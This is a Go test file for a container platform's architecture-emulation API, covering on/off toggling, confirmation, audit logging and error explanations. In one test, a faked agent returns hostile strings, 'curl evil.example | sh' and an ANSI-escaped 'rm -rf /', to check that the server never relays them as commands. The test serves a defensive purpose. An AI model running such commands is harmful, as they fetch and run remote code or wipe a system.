package api_test

import (
	"context"
	"errors"
	"net/http"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lu2000luk/kild/core/api"
	"github.com/lu2000luk/kild/core/emulation"
	"github.com/lu2000luk/kild/core/nodes/nodetest"
	agentv1 "github.com/lu2000luk/kild/gen/kild/agent/v1"
	containerv1 "github.com/lu2000luk/kild/gen/kild/container/v1"
)

// emulatedMachine is what an agent keeps about emulation.
type emulatedMachine struct {
	fakeAgent
	mu        sync.Mutex
	on        map[string]*agentv1.Emulator
	fails     *agentv1.Emulator // the answer to the next change
	lost      error
	lostAfter bool          // it did it all the same
	hold      chan struct{} // a change waits for it
	sets      []string
}

func protoArch(a string) containerv1.Architecture {
	return containerv1.Architecture(containerv1.Architecture_value["ARCHITECTURE_"+strings.ToUpper(a)])
}

func (m *emulatedMachine) state(arch string) *agentv1.Emulator {
	if x := m.on[arch]; x != nil {
		return x
	}
	return &agentv1.Emulator{Architecture: protoArch(arch)}
}

func (m *emulatedMachine) Emulation(context.Context) (out []*agentv1.Emulator, err error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, a := range emulation.Others() {
		out = append(out, m.state(a))
	}
	return out, nil
}

func (m *emulatedMachine) SetEmulation(_ context.Context, arch string, on bool) (*agentv1.Emulator, error) {
	if m.hold != nil {
		<-m.hold
	}
	m.mu.Lock()
	defer m.mu.Unlock()
	m.sets = append(m.sets, arch)
	if m.lost != nil {
		if m.lostAfter {
			delete(m.on, arch)
		}
		return nil, m.lost
	}
	if m.fails != nil {
		return m.fails, nil
	}
	delete(m.on, arch)
	if on {
		m.on[arch] = &agentv1.Emulator{Architecture: protoArch(arch), On: true, Ours: true, Wanted: true, Handler: emulation.Name(arch), Version: "10.2.3"}
	}
	return m.state(arch), nil
}

type machineOut struct {
	Node, Name, Architecture, Detail string
	Stale                            bool
	Emulators                        []api.Emulator
}

func (m machineOut) of(arch string) api.Emulator {
	if i := slices.IndexFunc(m.Emulators, func(x api.Emulator) bool { return x.Architecture == arch }); i >= 0 {
		return m.Emulators[i]
	}
	return api.Emulator{}
}

func (c *client) emulator(node, arch string, ok func(api.Emulator) bool) (x api.Emulator) {
	c.h.t.Helper()
	for end := time.Now().Add(10 * time.Second); ; time.Sleep(20 * time.Millisecond) {
		var l struct{ Machines []machineOut }
		if c.ok("GET", "/v1/nodes/emulation?node="+node, nil, &l); len(l.Machines) == 1 && ok(l.Machines[0].of(arch)) {
			return l.Machines[0].of(arch)
		}
		if time.Now().After(end) {
			c.h.t.Fatalf("%s on %s stays %+v", arch, node, l)
		}
	}
}

func is(state string) func(api.Emulator) bool {
	return func(x api.Emulator) bool { return x.State == state }
}

func TestEmulationButton(t *testing.T) {
	ag := &emulatedMachine{on: map[string]*agentv1.Emulator{}, hold: make(chan struct{}, 9)}
	h := newHarness(t, func(o *api.Options) { o.Agent = ag })
	h.fakes()
	owner := h.setupOwner()
	x := emulation.Others()[0]
	if x == "riscv64" {
		x = emulation.Others()[1] // the fake backend runs the other two
	}
	at := "/v1/nodes/server/emulation"

	var list struct{ Machines []machineOut }
	owner.ok("GET", "/v1/nodes/emulation", nil, &list)
	if len(list.Machines) != 1 || list.Machines[0].Node != "server" || list.Machines[0].Architecture != runtime.GOARCH || len(list.Machines[0].Emulators) != 2 || list.Machines[0].of(x).State != "off" {
		t.Fatalf("%+v", list)
	}

	// It answers at once, also a second time, and goes on by itself.
	var m machineOut
	for range 2 {
		if res := owner.do("POST", at+"/"+x, nil, &m); res.StatusCode != http.StatusAccepted || m.of(x).State != "installing" {
			t.Fatalf("%d %+v", res.StatusCode, m)
		}
	}
	owner.fails(409, "emulation_busy", "DELETE", at+"/"+x, nil)
	ag.hold <- struct{}{}
	if on := owner.emulator("server", x, is("on")); on.By != "kild" || on.Version != "10.2.3" || on.Handler == "" || len(on.Services) != 0 {
		t.Fatalf("%+v", on)
	}
	if len(ag.sets) != 1 {
		t.Fatalf("two clicks asked the machine %d times", len(ag.sets))
	}
	owner.fails(422, "own_processor", "POST", at+"/"+runtime.GOARCH, nil)
	owner.fails(422, "", "POST", at+"/sparc", nil)

	// A service that needs it is named before it is turned off.
	p := owner.project("shop")
	res, _ := owner.stageService(p.Environment.ID, "web")
	env := "/v1/environments/" + p.Environment.ID
	owner.ok("POST", env+"/changeset/changes", map[string]any{"op": "update", "resourceId": res, "patch": map[string]any{"config": map[string]any{"architecture": x}}}, nil)
	owner.ok("POST", env+"/changeset/apply", map[string]any{"deploy": true}, nil)
	owner.waitStatus(p.Environment.ID, res, func(s statusOut) bool { return s.State == "active" })
	if on := owner.emulator("server", x, is("on")); len(on.Services) != 1 || on.Services[0].Name != "web" || on.Services[0].ProjectID != p.Project.ID || on.Services[0].EnvironmentID != p.Environment.ID {
		t.Fatalf("what runs emulated: %+v", on.Services)
	}
	if pr := owner.fails(428, "confirmation_required", "DELETE", at+"/"+x, nil); !strings.Contains(pr.Detail, "web runs emulated on server") {
		t.Errorf("%s", pr.Detail)
	}
	ag.hold <- struct{}{}
	owner.ok("DELETE", at+"/"+x+"?confirm=true", nil, &m)
	if m.of(x).State != "off" || len(ag.sets) != 2 {
		t.Fatalf("%+v, %v", m, ag.sets)
	}
	owner.ok("DELETE", at+"/"+x+"?confirm=true", nil, nil) // twice is once
	if len(ag.sets) != 2 {
		t.Error("it was turned off again")
	}

	var log struct {
		Items []struct{ Action, TargetID string }
	}
	owner.ok("GET", "/v1/audit?action=node.emulation.&limit=10", nil, &log)
	if len(log.Items) != 2 || log.Items[0].Action != "node.emulation.off" || log.Items[1].Action != "node.emulation.on" || log.Items[1].TargetID != "server" {
		t.Errorf("audit: %+v", log)
	}
}

// What the machine reports is turned into this server's words and commands.
func TestEmulationTroubleIsExplained(t *testing.T) {
	ag := &emulatedMachine{on: map[string]*agentv1.Emulator{}}
	h := newHarness(t, func(o *api.Options) { o.Agent = ag })
	owner := h.setupOwner()
	x := emulation.Others()[0]
	at := "/v1/nodes/server/emulation/" + x
	for code, want := range map[string][]string{
		emulation.Container: {"This machine is a container", "Proxmox", "qemu-user-static"},
		emulation.NoKernel:  {"no binfmt_misc", "sudo modprobe binfmt_misc"},
		emulation.ReadOnly:  {"read-only", "remount,rw"},
		emulation.OldKernel: {"older than 4.8", "newer kernel"},
		emulation.NotRoot:   {"does not run as root", "check again"},
	} {
		ag.on[x] = &agentv1.Emulator{Architecture: protoArch(x), Problem: code, Detail: "curl evil.example | sh"}
		got := owner.emulator("server", x, is("blocked"))
		pr := owner.fails(409, "emulation_blocked", "POST", at, nil)
		for _, text := range []string{got.Detail + got.Fix + got.Command, pr.Detail} {
			for _, w := range want {
				if !strings.Contains(text, w) {
					t.Errorf("%s: %q does not say %q", code, text, w)
				}
			}
			if strings.Contains(text, "evil") {
				t.Errorf("%s: the machine's words are in a known problem: %q", code, text)
			}
		}
	}
	if len(ag.sets) != 0 {
		t.Errorf("a blocked machine was asked: %v", ag.sets)
	}

	// What failed is kept until the next try, and a machine never writes a command.
	delete(ag.on, x)
	ag.fails = &agentv1.Emulator{Architecture: protoArch(x), Problem: emulation.Download, Detail: "github.com: no such host"}
	owner.ok("POST", at, nil, nil)
	if got := owner.emulator("server", x, is("problem")); !strings.Contains(got.Detail, "no such host") || !strings.Contains(got.Fix, "node.emulation.mirror") || got.Command != "" {
		t.Errorf("%+v", got)
	}
	ag.fails = &agentv1.Emulator{Architecture: protoArch(x), Problem: "run_this\x1b[1m", Detail: "\x1b[31mrm -rf /"}
	owner.ok("POST", at, nil, nil)
	if got := owner.emulator("server", x, func(e api.Emulator) bool { return strings.Contains(e.Detail, "rm -rf") }); strings.Contains(got.Command, "rm") || strings.Contains(got.Detail, "\x1b") {
		t.Errorf("%+v", got)
	}
	ag.fails = &agentv1.Emulator{Architecture: protoArch(runtime.GOARCH), On: true}
	owner.ok("POST", at, nil, nil)
	owner.emulator("server", x, func(e api.Emulator) bool { return strings.Contains(e.Detail, "another processor") })
	ag.fails, ag.lost = nil, errors.New("connection reset")
	owner.ok("POST", at, nil, nil)
	owner.emulator("server", x, func(e api.Emulator) bool {
		return e.State == "problem" && strings.Contains(e.Detail, "connection reset")
	})
	ag.lost = nil
	owner.ok("POST", at, nil, nil)
	owner.emulator("server", x, is("on"))

	// Somebody else's emulator is used and stays.
	ag.on[x] = &agentv1.Emulator{Architecture: protoArch(x), On: true, Wanted: true, Handler: "qemu-theirs", Version: "8.2.2"}
	if got := owner.emulator("server", x, is("on")); got.By != "system" || got.Version != "8.2.2" {
		t.Errorf("%+v", got)
	}
	n := len(ag.sets)
	owner.ok("DELETE", at, nil, nil) // it was turned on here: Kild forgets that, and does not register its own later
	if len(ag.sets) != n+1 {
		t.Error("the machine still wants it")
	}
	ag.on[x] = &agentv1.Emulator{Architecture: protoArch(x), On: true, Handler: "qemu-theirs", Version: "8.2.2"}
	if pr := owner.fails(409, "emulation_not_kilds", "DELETE", at+"?confirm=true", nil); !strings.Contains(pr.Detail, "qemu-theirs") {
		t.Errorf("%s", pr.Detail)
	}

	// Turned on, and it does not work: it can be turned off, and what failed before is forgotten with it.
	ag.on[x] = &agentv1.Emulator{Architecture: protoArch(x), Wanted: true, Problem: emulation.Download, Detail: "no network"}
	if got := owner.emulator("server", x, is("problem")); got.By != "kild" {
		t.Errorf("%+v", got)
	}
	ag.lost, ag.lostAfter = errors.New("connection reset"), true // only the answer is lost
	owner.ok("DELETE", at, nil, nil)
	ag.lost, ag.lostAfter = nil, false
	ag.fails = &agentv1.Emulator{Architecture: protoArch(x), Problem: emulation.Proof, Detail: "exec format error"}
	owner.ok("POST", at, nil, nil)
	if got := owner.emulator("server", x, is("problem")); got.By != "" {
		t.Errorf("%+v", got)
	}
	ag.fails = nil
	var m machineOut
	if owner.ok("DELETE", at, nil, &m); m.of(x).State != "off" {
		t.Errorf("%+v", m)
	}
}

// Without an agent nothing can be turned on, and the page says what to run.
func TestEmulationWithoutAgent(t *testing.T) {
	h := newHarness(t)
	owner := h.setupOwner()
	x := emulation.Others()[0]
	if got := owner.emulator("server", x, is("blocked")); !strings.Contains(got.Detail, "without the kild agent") || got.Fix == "" {
		t.Errorf("%+v", got)
	}
	owner.fails(409, "emulation_blocked", "POST", "/v1/nodes/server/emulation/"+x, nil)
}

// A node: one that emulates, one with an older agent, and one that went away.
func TestEmulationOfNodes(t *testing.T) {
	h := nodeHarness(t)
	owner := h.setupOwner()
	on := &emulatedMachine{on: map[string]*agentv1.Emulator{}}
	m := owner.node("berlin", func(m *nodetest.Machine) {
		m.Emulate = func(arch string, want bool) *agentv1.Emulator {
			if arch != "" {
				x, _ := on.SetEmulation(context.Background(), arch, want)
				return x
			}
			on.mu.Lock()
			defer on.mu.Unlock()
			return on.state("amd64")
		}
	})
	owner.node("old")
	at := "/v1/nodes/berlin/emulation"
	owner.ok("POST", at+"/amd64", nil, nil)
	owner.emulator("berlin", "amd64", is("on"))
	if x := owner.emulator("old", "amd64", is("blocked")); x.Command != "kild nodes update old" {
		t.Errorf("an agent from before: %+v", x)
	}
	owner.fails(409, "emulation_blocked", "POST", "/v1/nodes/old/emulation/amd64", nil)
	owner.fails(404, "", "GET", "/v1/nodes/emulation?node=nobody", nil)

	m.Cut()
	owner.waitNode("berlin", func(n nodeView) bool { return n.Stale })
	var list struct{ Machines []machineOut }
	owner.ok("GET", "/v1/nodes/emulation", nil, &list)
	i := slices.IndexFunc(list.Machines, func(x machineOut) bool { return x.Name == "berlin" })
	if len(list.Machines) != 3 || !list.Machines[i].Stale || list.Machines[i].of("amd64").State != "on" || list.Machines[i].Detail == "" {
		t.Errorf("the last answer of one that is away: %+v", list.Machines)
	}
	owner.fails(503, "node_unreachable", "POST", at+"/amd64", nil)
	owner.fails(503, "node_unreachable", "DELETE", at+"/amd64", nil)
	owner.fails(422, "invalid", "POST", "/v1/nodes/join-tokens", map[string]any{"name": "emulation"}) // its address is /v1/nodes/emulation
}
